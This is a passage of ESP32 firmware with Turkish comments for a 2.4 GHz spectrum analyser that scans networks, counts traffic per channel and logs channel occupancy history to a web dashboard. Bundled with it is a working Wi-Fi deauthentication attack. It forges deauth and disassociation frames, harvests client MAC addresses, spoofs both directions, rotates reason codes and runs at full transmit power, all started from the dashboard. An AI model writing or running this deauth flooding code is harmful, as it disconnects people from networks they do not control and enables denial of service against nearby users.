  if (c >= 'a' && c <= 'f') return c - 'a' + 10;
  if (c >= 'A' && c <= 'F') return c - 'A' + 10;
  return -1;
}
bool parseHex6(const uint8_t* text, uint8_t* out) {
  for (int i = 0; i < 6; i++) {
    int hi = hexDigit(text[i * 2]), lo = hexDigit(text[i * 2 + 1]);
    if (hi < 0 || lo < 0) return false;
    out[i] = (hi << 4) | lo;
  }
  return true;
}

// 26 baytlık 802.11 yönetim çerçevesi (deauth ya da disassoc). Standart ofsetler:
// FC[0-1] duration[2-3] DA[4-9] SA[10-15] BSSID[16-21] seq[22-23] reason[24-25]
// seq alanı kasıtlı olarak sıfır bırakılır: esp_wifi_80211_tx'in en_sys_seq=true
// çağrısı sürücünün kendi sayacından gerçek bir sıra no yazar. Sabit seq=0 ile
// giden çerçeveleri alıcılar "zaten görülmüş" sayıp sessizce eler.
void buildMgmtFrame(uint8_t* buf, uint8_t subtype, const uint8_t* da, const uint8_t* sa, const uint8_t* bssid, uint8_t reason) {
  memset(buf, 0, 26);
  buf[0] = subtype;                 // FC: tip=yönetim (bit0-1=00); alt tip 0xC0=deauth, 0xA0=disassoc
  memcpy(buf + 4, da, 6);           // DA: alıcı
  memcpy(buf + 10, sa, 6);          // SA: sahte gönderici
  memcpy(buf + 16, bssid, 6);       // BSSID
  buf[24] = reason;                 // reason kodu
}

// Tek görev, tek kanal. Broadcast + yakalanan her istemciye hem deauth hem
// disassoc gönderir (modern cihazlar broadcast'i çoğu zaman yok sayar, bazıları
// da sadece disassoc'a tepki verir). deauthRunning false olunca kendini siler.
void deauthTask(void*) {
  const uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  uint8_t deauthBuf[26], disassocBuf[26];
  uint8_t targets[DEAUTH_MAX_TARGETS][6];
  uint32_t lastPrintSec = (uint32_t)-1;
  // AP'yi kapatmak yerine hedef kanala taşı: softAP(...,ch) kanalı istemci bağlıyken
  // de değiştirir (esp_wifi_set_channel'in ESP_FAIL sorunu yaşanmaz). Dashboard kısa
  // süre düşer, aynı SSID'ye yeni kanaldan kendiliğinden döner; "durdur" yine ulaşır.
  WiFi.softAP(AP_SSID, AP_PASS, deauthChannel);
  WiFi.setTxPower(WIFI_POWER_19_5dBm);  // menzil için saldırı boyunca tam güç
  uint8_t actualCh = 0; wifi_second_chan_t actualSecond;
  esp_wifi_get_channel(&actualCh, &actualSecond);
  Serial.printf("[deauth] AP kanal isteği %u -> gerçek %u\n", deauthChannel, actualCh);
  if (actualCh != deauthChannel) {
    Serial.println("[deauth] UYARI: AP hedef kanala geçemedi, paketler yanlış kanalda gidiyor!");
  }

  // Saldırıdan önce 1.5 sn yalnız dinle: istemcilerin gerçek MAC'lerini topla.
  // onPacket, deauthRunning iken hedef ağın istemcilerini deauthTargetMacs'e yazar.
  uint32_t collectUntil = millis() + 1500;
  while (deauthRunning && millis() < collectUntil) vTaskDelay(pdMS_TO_TICKS(50));
  deauthStartTime = millis();  // 45 sn ve ekran sayacı toplama bitince başlar

  // Sürücüler reason koduna farklı tepki verebilir; her turda değiştirerek
  // istemcinin bir tanesini "ciddiye alma" ihtimalini artırıyoruz.
  const uint8_t reasons[] = {1, 2, 4, 6, 7, 8};
  const int reasonCount = sizeof(reasons) / sizeof(reasons[0]);
  int reasonIdx = 0;

  while (deauthRunning && millis() - deauthStartTime < DEAUTH_DURATION_MS) {
    int n;
    portENTER_CRITICAL(&deauthMux);
    n = deauthTargetCount;
    memcpy(targets, deauthTargetMacs, n * 6);
    portEXIT_CRITICAL(&deauthMux);
    uint8_t reason = reasons[reasonIdx];
    reasonIdx = (reasonIdx + 1) % reasonCount;

    buildMgmtFrame(deauthBuf, 0xC0, broadcast, deauthBssid, deauthBssid, reason);
    buildMgmtFrame(disassocBuf, 0xA0, broadcast, deauthBssid, deauthBssid, reason);
    for (int b = 0; b < DEAUTH_BURST; b++) {
      esp_wifi_80211_tx(WIFI_IF_STA, deauthBuf, 26, true);
      esp_wifi_80211_tx(WIFI_IF_STA, disassocBuf, 26, true);
      deauthPackets += 2;
    }
    for (int t = 0; t < n; t++) {
      // Her iki yönde de gönder: AP->istemci (istemci düşsün) ve istemci->AP
      // (sahte gönderici; bazı AP'ler bunu da işleyip istemciyi kendi tarafından düşürür)
      buildMgmtFrame(deauthBuf, 0xC0, targets[t], deauthBssid, deauthBssid, reason);
      buildMgmtFrame(disassocBuf, 0xA0, targets[t], deauthBssid, deauthBssid, reason);
      for (int b = 0; b < DEAUTH_BURST; b++) {
        esp_wifi_80211_tx(WIFI_IF_STA, deauthBuf, 26, true);
        esp_wifi_80211_tx(WIFI_IF_STA, disassocBuf, 26, true);
        deauthPackets += 2;
      }
      buildMgmtFrame(deauthBuf, 0xC0, deauthBssid, targets[t], deauthBssid, reason);
      buildMgmtFrame(disassocBuf, 0xA0, deauthBssid, targets[t], deauthBssid, reason);
      for (int b = 0; b < DEAUTH_BURST; b++) {
        esp_wifi_80211_tx(WIFI_IF_STA, deauthBuf, 26, true);
        esp_wifi_80211_tx(WIFI_IF_STA, disassocBuf, 26, true);
        deauthPackets += 2;
      }
    }
    uint32_t sec = (millis() - deauthStartTime) / 1000;
    if (sec != lastPrintSec) {  // saniyede bir, WS kopsa da Seri porttan görünür
      lastPrintSec = sec;
      Serial.printf("[deauth %2lus] %u paket, %d unicast hedef\n", (unsigned long)sec, deauthPackets, n);
    }
    vTaskDelay(1);                  // ~1 ms: watchdog güvenli, web sunucu aç kalır
  }

  deauthRunning = false;
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);  // AP aynı ayarlarla yeniden açılır
  WiFi.setTxPower(WIFI_POWER_11dBm);          // ölçüm kirliliğini azaltan güce dön
  Serial.printf("Deauth durdu: %u paket gönderildi\n", deauthPackets);
  deauthTaskHandle = NULL;
  vTaskDelete(NULL);
}

void stopDeauth() {
  if (!deauthRunning) return;
  deauthRunning = false;
  // Görev vTaskDelay(1)'de; en geç birkaç ms içinde çıkar ve kendini siler (bitiş
  // mesajını ve kanal/güç geri yüklemesini deauthTask'in kendisi yapar)
  for (int i = 0; i < 100 && deauthTaskHandle != NULL; i++) delay(2);
}

// bssid'ye uyan ağı bulup deauth başlatır. Zaten çalışıyorsa önce durdurur.
bool startDeauth(const uint8_t* bssid) {
  int idx = -1;
  for (int i = 0; i < networkCount; i++)
    if (memcmp(networks[i].bssid, bssid, 6) == 0) { idx = i; break; }
  if (idx < 0) return false;

  stopDeauth();
  memcpy(deauthBssid, networks[idx].bssid, 6);
  deauthChannel = networks[idx].channel;
  deauthPackets = 0;
  deauthStartTime = millis();
  portENTER_CRITICAL(&deauthMux);
  deauthTargetCount = 0;           // önceki hedefin istemcileri yeni saldırıya karışmasın
  portEXIT_CRITICAL(&deauthMux);
  deauthRunning = true;

  WiFi.scanDelete();                // devam eden kanal taramasını bitir: kanal sabit kalsın
  if (xTaskCreatePinnedToCore(deauthTask, "deauth", 2560, NULL, 1, &deauthTaskHandle, 0) != pdPASS) {
    deauthRunning = false;
    return false;
  }
  Serial.printf("Deauth başladı: kanal %u  BSSID %02X:%02X:%02X:%02X:%02X:%02X\n",
    deauthChannel, deauthBssid[0], deauthBssid[1], deauthBssid[2],
    deauthBssid[3], deauthBssid[4], deauthBssid[5]);
  return true;
}

void startPacketCount() {
  clientSalt = esp_random();
  wifi_promiscuous_filter_t filter = {
    .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_CTRL
  };
  wifi_promiscuous_filter_t controlFilter = { .filter_mask = WIFI_PROMIS_CTRL_FILTER_MASK_ALL };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_ctrl_filter(&controlFilter);
  esp_wifi_set_promiscuous_rx_cb(onPacket);
  if (esp_wifi_set_promiscuous(true) != ESP_OK) Serial.println("HATA: paket sayımı başlatılamadı!");
}

void rememberNetwork(int result) {
  static FoundNetwork found;  // Yığında yer kaplamasın; sadece loop() kullanır
  found = {};
  memcpy(found.bssid, WiFi.BSSID(result), 6);
  copySsid(found.ssid, WiFi.SSID(result).c_str());
  found.channel = WiFi.channel(result);
  found.rssi = WiFi.RSSI(result);
  found.auth = (uint8_t)WiFi.encryptionType(result);
  found.lastSeen = millis();
  if (found.channel < 1 || found.channel > 13) return;

  int slot = 0;
  while (slot < networkCount && memcmp(networks[slot].bssid, found.bssid, 6) != 0) slot++;

  if (slot < networkCount && networks[slot].channel == found.channel) {
    portENTER_CRITICAL(&trafficMux);
    memcpy(networks[slot].ssid, found.ssid, sizeof(found.ssid));
    networks[slot].rssi = found.rssi;
    networks[slot].auth = found.auth;
    networks[slot].lastSeen = found.lastSeen;
    portEXIT_CRITICAL(&trafficMux);
    return;
  }
  if (slot == MAX_NETWORKS) {  // Liste dolu: en zayıfın yerine geç
    slot = 0;
    for (int i = 1; i < MAX_NETWORKS; i++) {
      if (networks[i].rssi < networks[slot].rssi) slot = i;
    }
    if (networks[slot].rssi >= found.rssi) return;
  }
  portENTER_CRITICAL(&trafficMux);
  networks[slot] = found;
  if (slot == networkCount) networkCount = slot + 1;
  portEXIT_CRITICAL(&trafficMux);
  Serial.printf("Yeni ağ: kanal %2d  %4d dBm  %s\n", found.channel, found.rssi, found.ssid);
}

// Sıradaki ziyaret: bir ağ bulunan kanallar ile 1-13 keşif turu dönüşümlü gider
uint8_t nextVisitChannel() {
  static uint8_t discovery = 0, busy = 0;
  static bool discoverNow = false;
  discoverNow = !discoverNow;
  if (!discoverNow) {
    for (int k = 1; k <= 13; k++) {
      uint8_t ch = (busy + k - 1) % 13 + 1;
      if (ch == homeChannel) continue;
      for (int i = 0; i < networkCount; i++) {
        if (networks[i].channel == ch) {
          busy = ch;
          return ch;
        }
      }
    }
  }
  discovery = discovery % 13 + 1;
  return discovery;
}

// Tek kanallık pasif tarama ile başka kanala kısa süre gidip döner. Kanalı elle
// değiştirmek yerine bu yol seçildi: sürücü her seferinde kendi kanalına döndüğü
// için bağlı telefonlar kopmaz.
void updateNetworks() {
  static uint32_t lastVisit = 0;
  static uint8_t visiting = 0;
  static int visitCount = 0;

  if (visiting == 0) {
    uint32_t wait = visitCount < 26 ? 50 : VISIT_INTERVAL_MS;  // Açılışta ilk tur hızlı
    if (millis() - lastVisit < wait) return;
    lastVisit = millis();
    uint8_t ch = nextVisitChannel();
    if (WiFi.scanNetworks(true, true, true, VISIT_MS, ch) == WIFI_SCAN_RUNNING) {
      visiting = ch;
      visitCount++;
    }
    return;
  }

  int found = WiFi.scanComplete();
  if (found == WIFI_SCAN_RUNNING) return;
  if (found >= 0) {
    if (visiting != homeChannel) awayMs[visiting] += VISIT_MS;
    for (int i = 0; i < found; i++) rememberNetwork(i);
    WiFi.scanDelete();
  }
  visiting = 0;
  lastVisit = millis();
}

// Sayaçları dinleme süresine böler. Kanal başına dinleme süresi farklı olduğu için
// ham paket sayıları ağlar arasında karşılaştırılamaz, saniye başına hız karşılaştırılır.
void updateTraffic() {
  static uint32_t lastUpdate = millis();
  uint32_t now = millis();
  if (now - lastUpdate < TRAFFIC_UPDATE_MS) return;
  uint32_t elapsed = now - lastUpdate, away = 0;
  lastUpdate = now;

  for (int ch = 1; ch <= 13; ch++) away += awayMs[ch];
  for (int ch = 1; ch <= 13; ch++) {
    uint32_t ms = ch == homeChannel ? (elapsed > away ? elapsed - away : 0) : awayMs[ch];
    awayMs[ch] = 0;
    listenSeconds[ch] = listenSeconds[ch] * TRAFFIC_DECAY + ms / 1000.0f;
  }

  portENTER_CRITICAL(&trafficMux);
  for (int i = 0; i < networkCount; i++) {
    FoundNetwork& n = networks[i];
    if (now - n.lastSeen > NETWORK_TIMEOUT_MS) {
      networks[i--] = networks[--networkCount];
      continue;
    }
    n.packets = n.packets * TRAFFIC_DECAY + n.newPackets;
    n.beacons = n.beacons * TRAFFIC_DECAY + n.newBeacons;
    n.totalPackets += n.newPackets;
    n.newPackets = n.newBeacons = 0;
  }
  portEXIT_CRITICAL(&trafficMux);
  networksPending = true;
}

float perSecond(float amount, uint8_t channel) {
  return listenSeconds[channel] > 0.05f ? amount / listenSeconds[channel] : 0;
}

// Beacon, modemin boştayken de yolladığı duyurudur (~10/sn); gerçek kullanım sayılmaz
float trafficPerSecond(const FoundNetwork& n) {
  return perSecond(max(0.0f, n.packets - n.beacons), n.channel);
}

void printTraffic() {
  Serial.println("Kanal  Sinyal    Trafik/sn  Beacon/sn  Cihaz  Toplam  Ağ");
  for (int i = 0; i < networkCount; i++) {
    const FoundNetwork& n = networks[i];
    Serial.printf("%5d  %4d dBm  %9.1f  %9.1f  %5d  %6lu  %s\n", n.channel, n.rssi, trafficPerSecond(n),
                  perSecond(n.beacons, n.channel), activeClients(n), (unsigned long)n.totalPackets, n.ssid);
  }
}

void sendNetworks() {
  static char buffer[4096];
  JsonDocument doc;
  JsonArray list = doc["networks"].to<JsonArray>();
  for (int i = 0; i < networkCount; i++) {
    JsonObject n = list.add<JsonObject>();
    n["ssid"] = (const char*)networks[i].ssid;
    char bssid[13];
    snprintf(bssid, sizeof(bssid), "%02X%02X%02X%02X%02X%02X",
      networks[i].bssid[0], networks[i].bssid[1], networks[i].bssid[2],
      networks[i].bssid[3], networks[i].bssid[4], networks[i].bssid[5]);
    n["bssid"] = bssid;
    n["ch"] = networks[i].channel;
    n["rssi"] = networks[i].rssi;
    n["sec"] = networks[i].auth;
    n["pmf"] = networks[i].pmf;
    n["pps"] = roundf(trafficPerSecond(networks[i]) * 10) / 10;
    n["beacons"] = roundf(perSecond(networks[i].beacons, networks[i].channel) * 10) / 10;
    n["total"] = networks[i].totalPackets;
    n["clients"] = activeClients(networks[i]);
    addVendors(networks[i], n);
  }
  ws.textAll(buffer, serializeJson(doc, buffer, sizeof(buffer)));
}

// ── 24 Saatlik Geçmiş ──
// Kanal doluluğunun 15 dakikalık ortalamaları kartta tutulur, böylece sayfa açık
// olmasa da kayıt sürer. Saat bilindikten sonra flash'a da yazılır.

// Dönem uzunluğu anahtarın parçası: süre değişirse eski kayıtlar yanlış okunmaz
#define HISTORY_TEXT(x) #x
#define HISTORY_NAME(x) "history" HISTORY_TEXT(x)
#define HISTORY_KEY HISTORY_NAME(HISTORY_PERIOD_S)

const uint32_t RELATIVE_LIMIT = 1000000;  // Bundan küçük dönem no'su "açılıştan beri" demektir

uint32_t uptimeSeconds() {
  return esp_timer_get_time() / 1000000;
}

uint32_t currentPeriod() {
  return (uptimeSeconds() + clockOffset) / HISTORY_PERIOD_S;
}

// Saatsiz kayıtlar bu açılışa aittir, yani flash'tan gelenlerden yenidir
uint32_t slotAge(const HistorySlot& slot) {
  return slot.period < RELATIVE_LIMIT ? slot.period + 0x80000000UL : slot.period;
}

// historyLock tutulurken çağrılır
void addSlot(const HistorySlot& added) {
  int target = 0;
  for (int i = 0; i < HISTORY_SLOTS; i++) {
    HistorySlot& slot = history[i];
    if (slot.samples > 0 && slot.period == added.period) {  // Aynı dönem: ağırlıklı birleştir
      uint32_t total = slot.samples + added.samples;
      for (int c = 0; c < WIFI_CHANNELS; c++) {
        slot.occupancy[c] = (slot.occupancy[c] * (uint32_t)slot.samples +
                             added.occupancy[c] * (uint32_t)added.samples + total / 2) / total;
      }
      slot.samples = min(total, (uint32_t)UINT16_MAX);
      return;
    }
    if (history[target].samples == 0) continue;
    if (slot.samples == 0 || slotAge(slot) < slotAge(history[target])) target = i;
  }
  history[target] = added;
}

HistorySlot openSlot() {
  HistorySlot slot = {};
  slot.period = slotPeriod;
  slot.samples = min(slotSamples, (uint32_t)UINT16_MAX);
  for (int c = 0; c < WIFI_CHANNELS && slotSamples > 0; c++) {
    slot.occupancy[c] = lroundf(slotSum[c] * 2 / slotSamples);
  }
  return slot;
}

void closeSlot() {
  if (slotSamples == 0) return;
  addSlot(openSlot());
  memset(slotSum, 0, sizeof(slotSum));
  slotSamples = 0;
}

void saveHistory() {
  if (clockOffset == 0) return;  // Saatsiz kayıt yeniden açılışta anlamını yitirir
  if (storage.putBytes(HISTORY_KEY, history, sizeof(history)) != sizeof(history)) {
    Serial.println("HATA: geçmiş flash'a yazılamadı");
  }
}

void loadHistory() {
  storage.begin("spectrum", false);
  if (storage.getBytesLength(HISTORY_KEY) == sizeof(history)) {
    storage.getBytes(HISTORY_KEY, history, sizeof(history));
  }
  int count = 0;
  for (int i = 0; i < HISTORY_SLOTS; i++) {
    if (history[i].period < RELATIVE_LIMIT) history[i].samples = 0;
    if (history[i].samples > 0) count++;
  }
  Serial.printf("Geçmiş: %d kayıt yüklendi\n", count);
}

// Saat ilk kez öğrenilince bu açılıştaki saatsiz kayıtlar gerçek zamana taşınır
void applyClock() {
  uint32_t clock = receivedClock;
  if (clock == 0) return;
  receivedClock = 0;
  int64_t offset = (int64_t)clock - uptimeSeconds();
  int64_t drift = offset - clockOffset;
  if (clockOffset != 0 && drift > -60 && drift < 60) return;

  xSemaphoreTake(historyLock, portMAX_DELAY);
  if (clockOffset == 0) {
    uint32_t shift = (offset + HISTORY_PERIOD_S / 2) / HISTORY_PERIOD_S;
    static HistorySlot moved[HISTORY_SLOTS];
    int count = 0;
    for (int i = 0; i < HISTORY_SLOTS; i++) {
      if (history[i].samples == 0 || history[i].period >= RELATIVE_LIMIT) continue;
      moved[count] = history[i];
      moved[count++].period += shift;
      history[i].samples = 0;
    }
    for (int i = 0; i < count; i++) addSlot(moved[i]);
    slotPeriod += shift;
  }
  clockOffset = offset;
  xSemaphoreGive(historyLock);
  Serial.println("Saat tarayıcıdan ayarlandı");
}

void recordHistory() {
  uint8_t snapshot[NUM_CHANNELS];
  portENTER_CRITICAL(&spectrumMux);
  memcpy(snapshot, spectrum, sizeof(snapshot));
  portEXIT_CRITICAL(&spectrumMux);

  uint32_t period = currentPeriod();
  bool closed = false;
  xSemaphoreTake(historyLock, portMAX_DELAY);
  if (period != slotPeriod) {
    closed = slotSamples > 0;
    closeSlot();
    slotPeriod = period;
  }
  for (int c = 0; c < WIFI_CHANNELS; c++) {
    int center = 12 + 5 * c;  // Kanal 1 = 2412 MHz; 20 MHz'lik bandın ortalaması
    uint32_t sum = 0;
    for (int i = center - 10; i <= center + 10; i++) sum += snapshot[i];
    slotSum[c] += sum / 21.0f;
  }
  slotSamples++;
  xSemaphoreGive(historyLock);
  if (closed) saveHistory();  // history'yi sadece loop() değiştirir, kilitsiz okunabilir
}

void sendHistory(AsyncWebServerRequest* request) {
  AsyncResponseStream* response = request->beginResponseStream("application/json");
  response->addHeader("Cache-Control", "no-store");
  response->printf("{\"period\":%d,\"slots\":[", HISTORY_PERIOD_S);
  bool first = true;
  xSemaphoreTake(historyLock, portMAX_DELAY);
  for (int i = 0; i <= HISTORY_SLOTS; i++) {
    HistorySlot slot = i < HISTORY_SLOTS ? history[i] : openSlot();
    if (slot.samples == 0 || slot.period < RELATIVE_LIMIT) continue;
    response->printf("%s[%lu,%u", first ? "" : ",", (unsigned long)slot.period, slot.samples);
    for (int c = 0; c < WIFI_CHANNELS; c++) response->printf(",%u", slot.occupancy[c]);
    response->print("]");
    first = false;
  }
  xSemaphoreGive(historyLock);
  response->print("]}");
  request->send(response);
}

void startWiFi() {
#ifdef USE_STA_MODE
  WiFi.mode(WIFI_STA);
  WiFi.begin(STA_SSID, STA_PASS);
  Serial.print("WiFi bağlanıyor");
  while (WiFi.status() != WL_CONNECTED) {
    delay(500);
    Serial.print(".");
  }
  Serial.printf("\nIP: %s\n", WiFi.localIP().toString().c_str());
#else
  WiFi.mode(WIFI_AP_STA);  // STA tarafı sadece ağ isimlerini taramak için
  if (!WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL)) {
    Serial.println("HATA: WiFi AP açılamadı!");
    return;
  }
  WiFi.setTxPower(WIFI_POWER_11dBm);  // Kendi yayınımız ölçümü daha az kirletsin
  Serial.printf("AP Modu: SSID=%s, IP=%s\n", AP_SSID, WiFi.softAPIP().toString().c_str());
#endif
}

void startWebServer() {
  ws.onEvent(onWsEvent);
  server.addHandler(&ws);

  server.on("/", HTTP_GET, [](AsyncWebServerRequest* request) {
    AsyncWebServerResponse* response = request->beginResponse(
      200, "text/html", (const uint8_t*)INDEX_HTML, sizeof(INDEX_HTML) - 1);
    response->addHeader("Cache-Control", "no-cache");  // Yeni firmware'de eski sayfa kalmasın
    request->send(response);
  });

  server.on("/chart.js", HTTP_GET, [](AsyncWebServerRequest* request) {
    AsyncWebServerResponse* response = request->beginResponse(
      200, "application/javascript", CHART_JS_GZ, sizeof(CHART_JS_GZ));
    response->addHeader("Content-Encoding", "gzip");
    response->addHeader("Cache-Control", "max-age=86400");
    request->send(response);
  });

  server.on("/history", HTTP_GET, sendHistory);

  server.begin();
  Serial.println("Web sunucu başladı!");
}

// ── Buton ──
// Kesme yerine loop() içinden okunur; seviye 30 ms sabit kalmadan kabul edilmez.
void handleButton() {
  static bool stable = HIGH, last = HIGH;
  static uint32_t changedAt = 0;
  bool level = digitalRead(BTN_PIN);
  if (level != last) {
    last = level;
    changedAt = millis();
  }
  if (level != stable && millis() - changedAt >= 30) {
    stable = level;
    if (stable == LOW) {
      scanning = !scanning;
      Serial.println(scanning ? "Tarama başladı" : "Tarama durdu");
    }
  }
}

void setup() {
  Serial.begin(115200);
  Serial.println("\n=== 2.4GHz Spektrum Analizörü ===");

  hspi.begin(HSPI_SCK, HSPI_MISO, HSPI_MOSI);
  vspi.begin(VSPI_SCK, VSPI_MISO, VSPI_MOSI);
  delay(100);  // nRF24 beslemesi otursun

  for (int i = 0; i < NUM_RADIOS; i++) {
    for (int attempt = 0; attempt < 3 && !modules[i].ok; attempt++) {
      modules[i].ok = initRadio(modules[i]);
      if (!modules[i].ok) delay(50);
    }
    Serial.printf("Modül %d... %s\n", i + 1, modules[i].ok ? "OK" : "HATA!");
  }

  pinMode(BTN_PIN, INPUT_PULLUP);

  historyLock = xSemaphoreCreateMutex();
  loadHistory();

  startWiFi();
  homeChannel = WiFi.channel();
  startPacketCount();
  startWebServer();

  mainTask = xTaskGetCurrentTaskHandle();
  xTaskCreatePinnedToCore(scanTask, "scan", 4096, NULL, 1, NULL, 1);
  Serial.println("Tarama başladı. Seri komutlar: s = anlık spektrum (JSON), d = modülleri karşılaştır, p = ağ trafiği, m = tarama modu (kapsama/çeşitleme/odak)");
}

void loop() {
  static char buffer[1024];
  static uint32_t lastSend = 0, lastStatus = 0, lastFrames = 0, lastDeauthPackets = 0;
  static float rate = 0;

  // Yeni kare gelince uyan; gelmese de butonu okumak için 20 ms'de bir dön
  bool newFrame = ulTaskNotifyTake(pdTRUE, pdMS_TO_TICKS(20)) > 0;
  handleButton();
  applyClock();
  if (newFrame) recordHistory();

  // Deauth istekleri WS görevinden gelir; ağır işi burada yap
  if (deauthRequest == 1) { deauthRequest = 0; startDeauth(deauthReqBssid); }
  else if (deauthRequest == 2) { deauthRequest = 0; stopDeauth(); }

  // Deauth çalışırken WiFi kanalı sabit kalmalı; ağ taraması kanal değiştirmesin
  if (!deauthRunning) {
    updateNetworks();
    updateTraffic();
  }

  uint32_t now = millis();
  if (now - lastStatus >= STATUS_INTERVAL_MS) {
    uint32_t frames = frameCount;
    rate = (frames - lastFrames) * 1000.0f / (now - lastStatus);
    lastFrames = frames;
    uint32_t dp = deauthPackets;
    deauthPps = deauthRunning ? (dp - lastDeauthPackets) * 1000UL / (now - lastStatus) : 0;
    lastDeauthPackets = dp;
    lastStatus = now;
    Serial.printf("[%lus] %.1f kare/sn, modüller %d%d%d%d, istemci %u, boş RAM %u\n",
                  (unsigned long)(now / 1000), rate,
                  moduleState(modules[0]), moduleState(modules[1]), moduleState(modules[2]), moduleState(modules[3]),
                  (unsigned)ws.count(), (unsigned)ESP.getFreeHeap());
    ws.cleanupClients();
  }

  // Tarama dursa bile durum bilgisi saniyede bir gitsin
  bool due = (newFrame && now - lastSend >= SEND_INTERVAL_MS) || now - lastSend >= 1000;
  if (due && ws.count() > 0 && ws.availableForWriteAll()) {
    lastSend = now;
    ws.textAll(buffer, buildJson(buffer, sizeof(buffer), rate));
  }

  if (networksPending && ws.count() > 0 && ws.availableForWriteAll()) {
    networksPending = false;
    sendNetworks();
  }

  if (Serial.available()) {
    char command = Serial.read();
    if (command == 's') {
      buildJson(buffer, sizeof(buffer), rate);
      Serial.println(buffer);
    } else if (command == 'p') {
      printTraffic();
    } else if (command == 'd') {
      compareRequested = true;
    } else if (command == 'm') {
      scanMode = (scanMode + 1) % 3;  // kapsama → çeşitleme → odak → kapsama
      const char* names[] = {"kapsama", "çeşitleme", "odak"};
      Serial.printf("Tarama modu: %s\n", names[scanMode]);
    }
  }
}
